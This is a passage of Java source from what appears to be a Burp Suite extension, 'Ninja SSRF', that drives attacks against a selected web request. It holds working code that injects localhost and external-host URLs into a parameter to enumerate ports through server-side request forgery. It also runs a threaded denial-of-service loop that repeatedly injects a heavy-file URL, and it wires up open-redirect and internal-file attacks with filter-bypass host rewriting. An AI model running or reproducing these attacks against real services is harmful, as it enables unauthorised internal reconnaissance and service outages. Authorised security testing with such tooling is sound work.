        JButton startBtn = new JButton("Start open redirect scan");
        startBtn.addActionListener(e -> startOpenRedirectAttack());
        form.add(startBtn, gc);

        root.add(form, BorderLayout.CENTER);
        openRedirectConfigDialog.setPreferredSize(new Dimension(560, 440));
        openRedirectConfigDialog.pack();
    }

    private void updateOpenRedirectDomainModeControls() {
        if (openRedirectCustomUrlField == null) {
            return;
        }
        boolean custom = openRedirectCustomDomainRadio != null && openRedirectCustomDomainRadio.isSelected();
        openRedirectCustomUrlField.setEnabled(custom);
    }

    public void onOpenRedirectConfigClosed() {
        openRedirectStopRequested = true;
        if (openRedirectExecutor != null) {
            openRedirectExecutor.shutdownNow();
            openRedirectExecutor = null;
        }
        if (openRedirectAttackDialog != null) {
            openRedirectAttackDialog.setVisible(false);
            openRedirectAttackDialog.dispose();
            openRedirectAttackDialog = null;
        }
        if (openRedirectConfigDialog != null) {
            openRedirectConfigDialog.setVisible(false);
            openRedirectConfigDialog.dispose();
            openRedirectConfigDialog = null;
        }
    }

    /**
     * Called when the Internal/XSPA configuration sub-tab is closed from the parent.
     * Stops any running scan and disposes the configuration dialog so memory can be reclaimed.
     */
    public void onInternalConfigClosed() {
        stopRequested = true;
        if (scanExecutor != null) {
            scanExecutor.shutdownNow();
            scanExecutor = null;
        }
        scanRunning = false;
        if (attackLogArea != null) {
            attackLogArea.setText("");
        }
        if (portResultModel != null) {
            portResultModel.clear();
        }
        if (configDialog != null) {
            configDialog.setVisible(false);
            configDialog.dispose();
            configDialog = null;
        }
    }

    /**
     * Called when the DoS/Heavy-file configuration sub-tab is closed from the parent.
     * Stops any running DoS attack and disposes its configuration dialog.
     */
    public void onDosConfigClosed() {
        stopDosAttackWorkers();
        dosExecutor = null;
        if (dosAttackDialog != null) {
            dosAttackDialog.setVisible(false);
            dosAttackDialog.dispose();
            dosAttackDialog = null;
        }
        if (dosConfigDialog != null) {
            dosConfigDialog.setVisible(false);
            dosConfigDialog.dispose();
            dosConfigDialog = null;
        }
    }

    /**
     * Called when the Internal files / Metadata configuration sub-tab is closed from the parent.
     * Stops any running file/metadata attack and disposes its configuration dialog.
     */
    public void onFileConfigClosed() {
        fileStopRequested = true;
        if (fileExecutor != null) {
            fileExecutor.shutdownNow();
            fileExecutor = null;
        }
        if (fileAttackDialog != null) {
            fileAttackDialog.setVisible(false);
            fileAttackDialog.dispose();
            fileAttackDialog = null;
        }
        if (fileConfigDialog != null) {
            fileConfigDialog.setVisible(false);
            fileConfigDialog.dispose();
            fileConfigDialog = null;
        }
    }

    private enum DetectionMode {
        STATUS, BODY, TIME, LENGTH
    }

    private static class ScanSample {
        final int port;
        final int status;
        final long elapsedMs;
        final int length;
        final String bodyHash;

        ScanSample(int port, int status, long elapsedMs, int length, String bodyHash) {
            this.port = port;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.length = length;
            this.bodyHash = bodyHash;
        }
    }

    /**
        * Run either Internal Port enumeration or XSPA based on the current configuration
        * in the internal/XSPA panel. Uses the chosen detection logic and only records
        * ports that deviate from the dominant (closed) pattern.
        */
    private void runInternalOrXspaScan() {
        if (attackLogArea == null) return;
        int targetIdx = targetCombo.getSelectedIndex();
        if (targetIdx < 0 || targetIdx >= targets.size()) {
            SwingUtilities.invokeLater(() -> JOptionPane.showMessageDialog(this,
                    "Select a target first in the Attacks tab.",
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE));
            return;
        }

        SSRFCandidate c = targets.get(targetIdx);
        IHttpRequestResponse baseMsg = c.getMessageInfo();
        if (baseMsg == null || baseMsg.getRequest() == null) {
            SwingUtilities.invokeLater(() -> attackLogArea.append("No base request available for this target.\n"));
            return;
        }

        String paramName = c.getParamName();
        if (paramName == null || paramName.isEmpty()) {
            SwingUtilities.invokeLater(() -> attackLogArea.append("No parameter name associated with this SSRF candidate; cannot inject.\n"));
            return;
        }

        final boolean internal = rbInternalEnum.isSelected();
        String host;
        if (internal) {
            host = rbInternal127.isSelected() ? "127.0.0.1" : "localhost";
        } else {
            host = xspaHostField.getText().trim();
            if (host.isEmpty()) {
                SwingUtilities.invokeLater(() -> JOptionPane.showMessageDialog(this,
                        "Please enter a domain or IP for XSPA.",
                        "Ninja SSRF", JOptionPane.WARNING_MESSAGE));
                return;
            }
        }

        // Base host before per-request bypass transformations
        final String baseHost = host;
        String displayHost = NinjaBypassConfig.applyToHost(baseHost);

        String scheme = rbHttp.isSelected() ? "http" : "https";

        DetectionMode mode;
        if (rbDetBody.isSelected()) {
            mode = DetectionMode.BODY;
        } else if (rbDetTime.isSelected()) {
            mode = DetectionMode.TIME;
        } else if (rbDetLength.isSelected()) {
            mode = DetectionMode.LENGTH;
        } else {
            mode = DetectionMode.STATUS;
        }

        // Capture values for use in lambdas
        final String targetHost = displayHost;
        final String targetScheme = scheme;
        final DetectionMode targetMode = mode;

        SwingUtilities.invokeLater(() -> {
            // Clear previous log and results
            attackLogArea.setText("");
            if (portResultModel != null) {
                portResultModel.clear();
            }
            attackLogArea.append("Starting " + (internal ? "Internal Port enumeration" : "XSPA") +
                    " against host " + targetHost + " using " + targetScheme.toUpperCase() + " and " + targetMode + " detection.\n");
        });

        // Guard: avoid multiple scans at once
        synchronized (this) {
            if (scanRunning) {
                SwingUtilities.invokeLater(() -> attackLogArea.append("A scan is already running. Please stop it before starting a new one.\n"));
                return;
            }
            scanRunning = true;
            stopRequested = false;
        }

        List<ScanSample> samples = Collections.synchronizedList(new ArrayList<>());
        byte[] baseReq = baseMsg.getRequest();

        int startPort = 1;
        int endPort = 65535;
        try {
            if (portStartField != null) {
                startPort = Math.max(1, Integer.parseInt(portStartField.getText().trim()));
            }
        } catch (NumberFormatException ignored) { startPort = 1; }
        try {
            if (portEndField != null) {
                endPort = Math.min(65535, Integer.parseInt(portEndField.getText().trim()));
            }
        } catch (NumberFormatException ignored) { endPort = 65535; }
        if (endPort < startPort) {
            int tmp = startPort;
            startPort = endPort;
            endPort = tmp;
        }

        final int totalPorts = endPort - startPort + 1;
        final boolean heavyPortUi = totalPorts > PORT_SCAN_HEAVY_THRESHOLD;
        final int scanPoolSize = heavyPortUi
                ? Math.min(32, Math.max(8, Runtime.getRuntime().availableProcessors() * 2))
                : Math.min(100, Math.max(4, Math.min(totalPorts, 100)));
        final int logEvery = heavyPortUi
                ? Math.max(2000, totalPorts / 50)
                : Math.max(1, totalPorts / 40);

        IParameter origParamFixed = helpers.getRequestParameter(baseReq, paramName);
        if (origParamFixed == null) {
            SwingUtilities.invokeLater(() -> attackLogArea.append(
                    "Could not find parameter '" + paramName + "' in base request.\n"));
            synchronized (this) {
                scanRunning = false;
            }
            return;
        }

        scanExecutor = Executors.newFixedThreadPool(scanPoolSize);

        // Open Intruder-style attack window showing each request in a table
        final int fStartPort = startPort;
        final int fEndPort = endPort;
        final String fHost = targetHost;
        final String fScheme = targetScheme;
        final String fBaseHost = baseHost;
        SwingUtilities.invokeLater(() -> {
            openAttackDialog(fScheme, fHost, fStartPort, fEndPort);
            if (heavyPortUi) {
                attackLogArea.append("Large port range (" + totalPorts + "): UI updates throttled; "
                        + "attack table will list open/suspicious ports only after detection.\n");
            }
        });

        final AtomicInteger completedPorts = new AtomicInteger(0);

        for (int port = startPort; port <= endPort; port++) {
            final int p = port;
            scanExecutor.submit(() -> {
                if (stopRequested) return;
                String effectiveHost = NinjaBypassConfig.applyToHostForPort(fBaseHost, fStartPort, p);
                String injected = targetScheme + "://" + effectiveHost + ":" + p + "/";
                try {
                    byte[] scanReq = BurpParameterInjection.updateParameterValue(helpers, baseReq, origParamFixed, injected,
                            origParamFixed.getType() == IParameter.PARAM_URL);
                    if (scanReq == null) {
                        SwingUtilities.invokeLater(() -> attackLogArea.append(
                                "Could not update parameter '" + paramName + "' (unsupported type or bad offsets).\n"));
                        return;
                    }

                    long startNs = System.nanoTime();
                    IHttpRequestResponse respMsg = callbacks.makeHttpRequest(baseMsg.getHttpService(), scanReq);
                    long elapsedMs = (System.nanoTime() - startNs) / 1_000_000L;

                    int statusCode = -1;
                    int bodyLen = 0;
                    String bodyHash = "";
                    byte[] respBytes = null;
                    if (respMsg != null && respMsg.getResponse() != null) {
                        respBytes = respMsg.getResponse();
                        try {
                            burp.IResponseInfo ri = helpers.analyzeResponse(respBytes);
                            statusCode = ri.getStatusCode();
                            int bodyOff = ri.getBodyOffset();
                            bodyLen = respBytes.length - bodyOff;
                            int sliceEnd = Math.min(respBytes.length, bodyOff + 512);
                            bodyHash = Integer.toHexString(Arrays.hashCode(Arrays.copyOfRange(respBytes, bodyOff, sliceEnd)));
                        } catch (Exception ex) {
                            bodyHash = "ERR";
                        }
                    }

                    ScanSample sample = new ScanSample(p, statusCode, elapsedMs, bodyLen, bodyHash);
                    samples.add(sample);

                    int done = completedPorts.incrementAndGet();
                    if (done == 1 || done == totalPorts || (done % logEvery == 0)) {
                        final int fDone = done;
                        SwingUtilities.invokeLater(() -> attackLogArea.append(
                                "Progress: " + fDone + "/" + totalPorts + " ports probed...\n"));
                    }

                    if (!heavyPortUi) {
                        final int fStatusCode = statusCode;
                        final long fElapsedMs = elapsedMs;
                        final int fBodyLen = bodyLen;
                        final int fPort = p;
                        final String fUrl = injected;
                        final byte[] fReq = scanReq != null ? scanReq.clone() : null;
                        final byte[] fResp = respBytes != null ? respBytes.clone() : null;
                        SwingUtilities.invokeLater(() ->
                                recordAttackRequest(fPort, fUrl, fStatusCode, fElapsedMs, fBodyLen, fReq, fResp, false));
                    }
                } catch (Exception ex) {
                    final String msgErr = ex.getMessage();
                    final int fPortErr = p;
                    SwingUtilities.invokeLater(() -> attackLogArea.append(
                            "Error scanning port " + fPortErr + ": " + msgErr + "\n"));
                }
            });
        }

        scanExecutor.shutdown();
        try {
            scanExecutor.awaitTermination(Long.MAX_VALUE, TimeUnit.MILLISECONDS);
        } catch (InterruptedException ignored) {
            // interruption can happen on stop; just proceed with whatever samples we have
        } finally {
            scanExecutor = null;
        }

        // If user requested stop, just log and exit without computing detections
        if (stopRequested) {
            SwingUtilities.invokeLater(() -> attackLogArea.append("Scan stopped by user.\n"));
            scanRunning = false;
            return;
        }

        // Decide baseline (closed) and open ports based on selected detection mode
        List<ScanSample> opens = new ArrayList<>();
        switch (mode) {
            case STATUS:
                Map<Integer, Integer> statusCounts = new HashMap<>();
                for (ScanSample s : samples) {
                    statusCounts.merge(s.status, 1, Integer::sum);
                }
                int baselineStatus = samples.isEmpty() ? -1 :
                        statusCounts.entrySet().stream().max(Map.Entry.comparingByValue()).get().getKey();
                for (ScanSample s : samples) {
                    if (s.status != baselineStatus) {
                        opens.add(s);
                    }
                }
                break;
            case BODY:
                Map<String, Integer> bodyCounts = new HashMap<>();
                for (ScanSample s : samples) {
                    bodyCounts.merge(s.bodyHash, 1, Integer::sum);
                }
                String baselineHash = samples.isEmpty() ? "" :
                        bodyCounts.entrySet().stream().max(Map.Entry.comparingByValue()).get().getKey();
                for (ScanSample s : samples) {
                    if (!s.bodyHash.equals(baselineHash)) {
                        opens.add(s);
                    }
                }
                break;
            case TIME:
                Map<Integer, Integer> timeBuckets = new HashMap<>();
                for (ScanSample s : samples) {
                    int bucket = (int) (s.elapsedMs / 200); // 200ms buckets
                    timeBuckets.merge(bucket, 1, Integer::sum);
                }
                int baselineBucket = samples.isEmpty() ? 0 :
                        timeBuckets.entrySet().stream().max(Map.Entry.comparingByValue()).get().getKey();
                for (ScanSample s : samples) {
                    int bucket = (int) (s.elapsedMs / 200);
                    if (bucket != baselineBucket) {
                        opens.add(s);
                    }
                }
                break;
            case LENGTH:
                Map<Integer, Integer> lenCounts = new HashMap<>();
                for (ScanSample s : samples) {
                    lenCounts.merge(s.length, 1, Integer::sum);
                }
                int baselineLen = samples.isEmpty() ? 0 :
                        lenCounts.entrySet().stream().max(Map.Entry.comparingByValue()).get().getKey();
                for (ScanSample s : samples) {
                    if (s.length != baselineLen) {
                        opens.add(s);
                    }
                }
                break;
        }

        final List<PortAttackRecord> heavyOpenRows = new ArrayList<>();
        if (heavyPortUi && !opens.isEmpty()) {
            for (ScanSample s : opens) {
                try {
                    String effectiveHost = NinjaBypassConfig.applyToHostForPort(fBaseHost, fStartPort, s.port);
                    String injected = fScheme + "://" + effectiveHost + ":" + s.port + "/";
                    byte[] scanReq = BurpParameterInjection.updateParameterValue(helpers, baseReq, origParamFixed, injected,
                            origParamFixed.getType() == IParameter.PARAM_URL);
                    if (scanReq == null) {
                        continue;
                    }
                    long startNs = System.nanoTime();
                    IHttpRequestResponse respMsg = callbacks.makeHttpRequest(baseMsg.getHttpService(), scanReq);
                    long elapsedMs = (System.nanoTime() - startNs) / 1_000_000L;
                    int statusCode = -1;
                    int bodyLen = 0;
                    byte[] respBytes = null;
                    if (respMsg != null && respMsg.getResponse() != null) {
                        respBytes = respMsg.getResponse();
                        try {
                            burp.IResponseInfo ri = helpers.analyzeResponse(respBytes);
                            statusCode = ri.getStatusCode();
                            int bodyOff = ri.getBodyOffset();
                            bodyLen = respBytes.length - bodyOff;
                        } catch (Exception ignored) {
                        }
                    }
                    heavyOpenRows.add(new PortAttackRecord(
                            s.port, injected, statusCode, elapsedMs, bodyLen,
                            scanReq.clone(), respBytes != null ? respBytes.clone() : null));
                } catch (Exception ignored) {
                }
            }
        }

        // Push open ports into result table
        final boolean fHeavyPortUi = heavyPortUi;
        SwingUtilities.invokeLater(() -> {
            if (fHeavyPortUi) {
                for (PortAttackRecord r : heavyOpenRows) {
                    recordAttackRequest(r.port, r.url, r.status, r.elapsedMs, r.length, r.request, r.response, false);
                }
            }
            for (ScanSample s : opens) {
                String note;
                switch (mode) {
                    case STATUS:
                        note = "status=" + s.status;
                        break;
                    case BODY:
                        note = "body hash=" + s.bodyHash;
                        break;
                    case TIME:
                        note = "time=" + s.elapsedMs + "ms";
                        break;
                    case LENGTH:
                        note = "len=" + s.length;
                        break;
                    default:
                        note = "";
                }
                recordOpenPort(s.port, note);
            }
            attackLogArea.append("Scan complete. Open/suspicious ports shown in the Results table.\n");
            scanRunning = false;
            if (attackTable != null) {
                SortableTableHelper.refreshSort(attackTable);
            }
        });
    }

    private void ensureConfigDialog() {
        if (configDialog != null) return;

        java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
        configDialog = new JDialog(owner, "Internal Port enumeration / XSPA configuration", Dialog.ModalityType.MODELESS);

        JPanel root = new JPanel(new BorderLayout(10, 10));
        root.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        configDialog.setContentPane(root);

        // Target label + Close button in a header bar
        configTargetLabel = new JLabel();
        configTargetLabel.setFont(configTargetLabel.getFont().deriveFont(Font.BOLD));
        JPanel header = new JPanel(new BorderLayout(5, 5));
        header.add(configTargetLabel, BorderLayout.CENTER);
        JButton closeConfigBtn = new JButton("Close");
        closeConfigBtn.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, NinjaSSRFAttackTab.this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).closeInternalConfigTab();
            }
        });
        header.add(closeConfigBtn, BorderLayout.EAST);
        root.add(header, BorderLayout.NORTH);

        // Center: config form (left) + results (right)
        JPanel configForm = new JPanel(new GridBagLayout());
        GridBagConstraints gc = new GridBagConstraints();
        gc.insets = new Insets(4, 4, 4, 4);
        gc.anchor = GridBagConstraints.WEST;
        gc.gridx = 0; gc.gridy = 0;

        // Attack type
        configForm.add(new JLabel("Attack type:"), gc);
        gc.gridx = 1;
        rbInternalEnum = new JRadioButton("Internal port enumeration", true);
        rbXspa = new JRadioButton("XSPA (external host)");
        ButtonGroup grpType = new ButtonGroup();
        grpType.add(rbInternalEnum);
        grpType.add(rbXspa);
        JPanel typePanel = new JPanel(new GridLayout(2, 1, 2, 2));
        typePanel.add(rbInternalEnum);
        typePanel.add(rbXspa);
        configForm.add(typePanel, gc);

        // Internal host options
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("Internal host:"), gc);
        gc.gridx = 1;
        rbInternal127 = new JRadioButton("127.0.0.1", true);
        rbInternalLocalhost = new JRadioButton("localhost");
        ButtonGroup grpInternalHost = new ButtonGroup();
        grpInternalHost.add(rbInternal127);
        grpInternalHost.add(rbInternalLocalhost);
        JPanel internalHostPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        internalHostPanel.add(rbInternal127);
        internalHostPanel.add(rbInternalLocalhost);
        configForm.add(internalHostPanel, gc);

        // XSPA host
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("XSPA host (domain/IP):"), gc);
        gc.gridx = 1;
        xspaHostField = new JTextField(18);
        configForm.add(xspaHostField, gc);

        // Scheme
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("Scheme:"), gc);
        gc.gridx = 1;
        rbHttp = new JRadioButton("http", true);
        rbHttps = new JRadioButton("https");
        ButtonGroup grpScheme = new ButtonGroup();
        grpScheme.add(rbHttp);
        grpScheme.add(rbHttps);
        JPanel schemePanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        schemePanel.add(rbHttp);
        schemePanel.add(rbHttps);
        configForm.add(schemePanel, gc);

        // Port range
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("Port range:"), gc);
        gc.gridx = 1;
        JPanel portPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        portStartField = new JTextField("1", 5);
        portEndField = new JTextField("65535", 6);
        portPanel.add(new JLabel("From"));
        portPanel.add(portStartField);
        portPanel.add(new JLabel("to"));
        portPanel.add(portEndField);
        configForm.add(portPanel, gc);

        // Ninja Bypasses (shared across all configuration windows)
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("Ninja Bypasses:"), gc);
        gc.gridx = 1;
        ninjaBypassesCombo = new JComboBox<>(NinjaBypassConfig.getBypassOptions());
        ninjaBypassesCombo.setSelectedItem(NinjaBypassConfig.getCurrentBypass());
        ninjaBypassesCombo.addActionListener(e -> NinjaBypassConfig.setCurrentBypass((String) ninjaBypassesCombo.getSelectedItem()));
        configForm.add(ninjaBypassesCombo, gc);

        // Detection logic
        gc.gridx = 0; gc.gridy++;
        configForm.add(new JLabel("Detection logic:"), gc);
        gc.gridx = 1;
        rbDetStatus = new JRadioButton("Status code based", true);
        rbDetBody = new JRadioButton("Response content based");
        rbDetTime = new JRadioButton("Time based");
        rbDetLength = new JRadioButton("Response length based");
        ButtonGroup grpDetect = new ButtonGroup();
        grpDetect.add(rbDetStatus);
        grpDetect.add(rbDetBody);
        grpDetect.add(rbDetTime);
        grpDetect.add(rbDetLength);
        JPanel detectPanel = new JPanel(new GridLayout(4, 1, 2, 2));
        detectPanel.add(rbDetStatus);
        detectPanel.add(rbDetBody);
        detectPanel.add(rbDetTime);
        detectPanel.add(rbDetLength);
        configForm.add(detectPanel, gc);

        // Start button (runs scan in background)
        gc.gridx = 0; gc.gridy++;
        gc.gridwidth = 2;
        gc.anchor = GridBagConstraints.CENTER;
        JButton startBtn = new JButton("Start scan");
        startBtn.addActionListener(e -> {
            new Thread(this::runInternalOrXspaScan, "Ninja-SSRF-Internal-XSPA").start();
        });
        configForm.add(startBtn, gc);

        // Results table (right side) – only open ports are shown here
        portResultModel = new PortResultTableModel();
        resultTable = new JTable(portResultModel);
        SortableTableHelper.install(resultTable, 0, SortOrder.DESCENDING);
        resultTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
        JScrollPane resultsScroll = new JScrollPane(resultTable);
        resultsScroll.setBorder(BorderFactory.createTitledBorder("Results"));

        JSplitPane centerSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT,
                new JScrollPane(configForm), resultsScroll);
        centerSplit.setResizeWeight(0.45);
        root.add(centerSplit, BorderLayout.CENTER);

        // Log area at bottom with controls
        attackLogArea = new JTextArea(6, 80);
        attackLogArea.setEditable(false);
        attackLogArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
        JScrollPane logScroll = new JScrollPane(attackLogArea);
        logScroll.setBorder(BorderFactory.createTitledBorder("Attack log"));

        JButton stopBtn = new JButton("Stop attack");
        stopBtn.addActionListener(e -> {
            stopRequested = true;
            if (scanExecutor != null) {
                scanExecutor.shutdownNow();
            }
        });

        JButton clearLogBtn = new JButton("Clear log");
        clearLogBtn.addActionListener(e -> attackLogArea.setText(""));

        JPanel logToolbar = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        logToolbar.add(stopBtn);
        logToolbar.add(clearLogBtn);

        JPanel logPanel = new JPanel(new BorderLayout());
        logPanel.add(logToolbar, BorderLayout.NORTH);
        logPanel.add(logScroll, BorderLayout.CENTER);

        root.add(logPanel, BorderLayout.SOUTH);

        configDialog.setPreferredSize(new Dimension(800, 500));

        // Wire dynamic enable/disable for internal vs XSPA host inputs
        rbInternalEnum.addActionListener(e -> updateHostInputsEnabled());
        rbXspa.addActionListener(e -> updateHostInputsEnabled());
        updateHostInputsEnabled();
    }

    private void updateHostInputsEnabled() {
        boolean internal = rbInternalEnum.isSelected();
        if (rbInternal127 != null) {
            rbInternal127.setEnabled(internal);
        }
        if (rbInternalLocalhost != null) {
            rbInternalLocalhost.setEnabled(internal);
        }
        if (xspaHostField != null) {
            xspaHostField.setEnabled(!internal);
        }
    }

    /**
     * Record an attack request/response into the Intruder-style attack window.
     */
    private void recordAttackRequest(int port, String url, int status, long elapsedMs, int length,
                                     byte[] request, byte[] response, boolean refreshSort) {
        if (attackTableModel == null) return;
        attackTableModel.addAttack(port, url, status, elapsedMs, length, request, response);
        if (refreshSort && attackTable != null) {
            SortableTableHelper.refreshSort(attackTable);
        }
    }

    /**
     * Dispose all state related to Attacks and Internal/XSPA so the parent tab
     * can safely close the sub-tabs and free memory.
     */
    public void disposeAllAttackState() {
        // Stop any running scans
        stopRequested = true;
        if (scanExecutor != null) {
            scanExecutor.shutdownNow();
            scanExecutor = null;
        }
        scanRunning = false;

        // Clear attack targets and parameter metadata
        targets.clear();
        paramsByKey.clear();
        currentParamDescriptors = new ArrayList<>();
        availableModel.clear();
        attackParamsModel.setParams(new ArrayList<>());
        SortableTableHelper.refreshSort(attackParamsTable);

        // Close attack dialog if open
        if (attackDialog != null) {
            attackDialog.setVisible(false);
            attackDialog.dispose();
            attackDialog = null;
        }

        // Close config dialog if it was created
        if (configDialog != null) {
            configDialog.setVisible(false);
            configDialog.dispose();
            configDialog = null;
        }

        // Close DoS dialogs and stop executors
        stopDosAttackWorkers();
        dosExecutor = null;
        if (dosAttackDialog != null) {
            dosAttackDialog.setVisible(false);
            dosAttackDialog.dispose();
            dosAttackDialog = null;
        }
        if (dosConfigDialog != null) {
            dosConfigDialog.setVisible(false);
            dosConfigDialog.dispose();
            dosConfigDialog = null;
        }

        fileStopRequested = true;
        if (fileExecutor != null) {
            fileExecutor.shutdownNow();
            fileExecutor = null;
        }
        if (fileAttackDialog != null) {
            fileAttackDialog.setVisible(false);
            fileAttackDialog.dispose();
            fileAttackDialog = null;
        }
        if (fileConfigDialog != null) {
            fileConfigDialog.setVisible(false);
            fileConfigDialog.dispose();
            fileConfigDialog = null;
        }

        openRedirectStopRequested = true;
        if (openRedirectExecutor != null) {
            openRedirectExecutor.shutdownNow();
            openRedirectExecutor = null;
        }
        if (openRedirectAttackDialog != null) {
            openRedirectAttackDialog.setVisible(false);
            openRedirectAttackDialog.dispose();
            openRedirectAttackDialog = null;
        }
        openRedirectAttackHeaderLabel = null;
        if (openRedirectConfigDialog != null) {
            openRedirectConfigDialog.setVisible(false);
            openRedirectConfigDialog.dispose();
            openRedirectConfigDialog = null;
        }
    }

    /**
     * When a row is selected in the attack table, show its request/response.
     */
    private void updateAttackDetailFromSelection() {
        if (attackTable == null || attackTableModel == null) return;
        int viewRow = attackTable.getSelectedRow();
        if (viewRow < 0) return;
        int modelRow = attackTable.convertRowIndexToModel(viewRow);
        AttackRow r = attackTableModel.getRow(modelRow);
        if (r == null) return;

        if (attackRequestArea != null) {
            if (r.request != null) {
                attackRequestArea.setText(helpers.bytesToString(r.request));
            } else {
                attackRequestArea.setText("");
            }
            attackRequestArea.setCaretPosition(0);
        }
        if (attackResponseArea != null) {
            if (r.response != null) {
                attackResponseArea.setText(helpers.bytesToString(r.response));
            } else {
                attackResponseArea.setText("");
            }
            attackResponseArea.setCaretPosition(0);
        }
    }

    /**
     * Stop DoS worker threads (Stop button, Close, or window X). In-flight HTTP may still complete.
     */
    private void stopDosAttackWorkers() {
        dosStopRequested = true;
        final ExecutorService exec = dosExecutor;
        if (exec == null) {
            return;
        }
        new Thread(() -> {
            exec.shutdown();
            try {
                if (!exec.awaitTermination(DOS_GRACEFUL_STOP_WAIT_MS, TimeUnit.MILLISECONDS)) {
                    exec.shutdownNow();
                }
            } catch (InterruptedException ignored) {
                Thread.currentThread().interrupt();
                exec.shutdownNow();
            }
        }, "Ninja-SSRF-DoS-Stop").start();
    }

    /**
     * Build a request with the heavy-file URL injected into the chosen attack parameter.
     * {@code heavyRaw} is plain text; URL parameters are encoded at injection time.
     */
    private byte[] buildDosInjectionRequest(byte[] baseReq, IHttpRequestResponse baseMsg, AttackParam ap,
                                            String heavyRaw) {
        if (heavyRaw == null) {
            return null;
        }
        if ("Header".equals(ap.location)) {
            return replaceHttpHeaderForOpenRedirect(baseReq, baseMsg, ap, heavyRaw);
        }
        IParameter orig = findParameterForAttackParam(baseReq, baseMsg, ap);
        if (orig == null) {
            return null;
        }
        return BurpParameterInjection.updateParameterValue(helpers, baseReq, orig, heavyRaw,
                orig.getType() == IParameter.PARAM_URL, true);
    }

    /**
     * Start the DoS via heavy file attack using the current configuration.
     */
    private void startDosAttack() {
        Component dosUiParent = dosConfigDialog != null ? dosConfigDialog : SwingUtilities.getWindowAncestor(this);
        if (dosUiParent == null) {
            dosUiParent = this;
        }
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            JOptionPane.showMessageDialog(dosUiParent,
                    "Select a target first in the Attacks tab.",
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        SSRFCandidate c = targets.get(idx);
        IHttpRequestResponse baseMsg = c.getMessageInfo();
        if (baseMsg == null || baseMsg.getRequest() == null) {
            JOptionPane.showMessageDialog(dosUiParent,
                    "No base request available for this target.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }
        List<AttackParam> dosSlots = resolveOpenRedirectParams(c);
        if (dosSlots.isEmpty()) {
            JOptionPane.showMessageDialog(dosUiParent,
                    "Add at least one parameter under \"Parameters to attack\" in the Param selector first.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }
        final AttackParam dosParam = dosSlots.get(0);

        String heavyUrl = (String) dosFileCombo.getSelectedItem();
        if (heavyUrl == null || heavyUrl.trim().isEmpty()) {
            JOptionPane.showMessageDialog(dosUiParent,
                    "Select a heavy file URL first.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }
        final String heavyRaw = heavyUrl.trim();
        dosAttackService = baseMsg.getHttpService();

        int threads = (Integer) dosThreadsSpinner.getValue();
        int maxRequests = (Integer) dosMaxRequestsSpinner.getValue();

        // Open DoS attack window
        openDosAttackDialog(c.getMethod(), c.getUrl(), heavyRaw, threads, maxRequests);

        dosStopRequested = false;
        if (dosExecutor != null) {
            dosExecutor.shutdownNow();
        }
        dosExecutor = Executors.newFixedThreadPool(threads);

        byte[] baseReq = baseMsg.getRequest();
        java.util.concurrent.atomic.AtomicInteger counter = new java.util.concurrent.atomic.AtomicInteger(0);
        final java.util.concurrent.Semaphore inFlightGate = new java.util.concurrent.Semaphore(threads);

        for (int i = 0; i < threads; i++) {
            dosExecutor.submit(() -> {
                while (!dosStopRequested && !Thread.currentThread().isInterrupted()) {
                    try {
                        inFlightGate.acquire();
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                    int idxReq = counter.getAndIncrement();
                    if (idxReq >= maxRequests) {
                        inFlightGate.release();
                        break;
                    }
                    String injected = heavyRaw;
                    try {
                        byte[] dosReq = buildDosInjectionRequest(baseReq, baseMsg, dosParam, heavyRaw);
                        if (dosReq == null) {
                            final String msgErr = "Could not inject into parameter '" + dosParam.name + "' ("
                                    + dosParam.location + ") for DoS attack.\n";
                            SwingUtilities.invokeLater(() -> {
                                if (dosAttackRequestArea != null) {
                                    dosAttackRequestArea.append(msgErr);
                                }
                            });
                            break;
                        }

                        if (dosStopRequested || Thread.currentThread().isInterrupted()) {
                            break;
                        }
                        long startNs = System.nanoTime();
                        IHttpRequestResponse respMsg = callbacks.makeHttpRequest(baseMsg.getHttpService(), dosReq);
                        long elapsedMs = (System.nanoTime() - startNs) / 1_000_000L;

                        int statusCode = -1;
                        int bodyLen = 0;
                        byte[] respBytes = null;
                        if (respMsg != null && respMsg.getResponse() != null) {
                            respBytes = respMsg.getResponse();
                            try {
                                burp.IResponseInfo ri = helpers.analyzeResponse(respBytes);
                                statusCode = ri.getStatusCode();
                                int bodyOff = ri.getBodyOffset();
                                bodyLen = respBytes.length - bodyOff;
                            } catch (Exception ignored) {
                            }
                        }

                        final int fIndex = idxReq + 1;
                        final int fStatus = statusCode;
                        final long fElapsed = elapsedMs;
                        final int fLen = bodyLen;
                        final byte[] fReq = dosReq != null ? dosReq.clone() : null;
                        final byte[] fResp = respBytes != null ? respBytes.clone() : null;
                        SwingUtilities.invokeLater(() -> recordDosAttack(fIndex, fStatus, fElapsed, fLen, injected, fReq, fResp));
                    } catch (Exception ex) {
                        final String msgErr = ex.getMessage();
                        final int fIndex = idxReq + 1;
                        SwingUtilities.invokeLater(() -> {
                            if (dosAttackRequestArea != null) {
                                dosAttackRequestArea.append("Error on request #" + fIndex + ": " + msgErr + "\n");
                            }
                        });
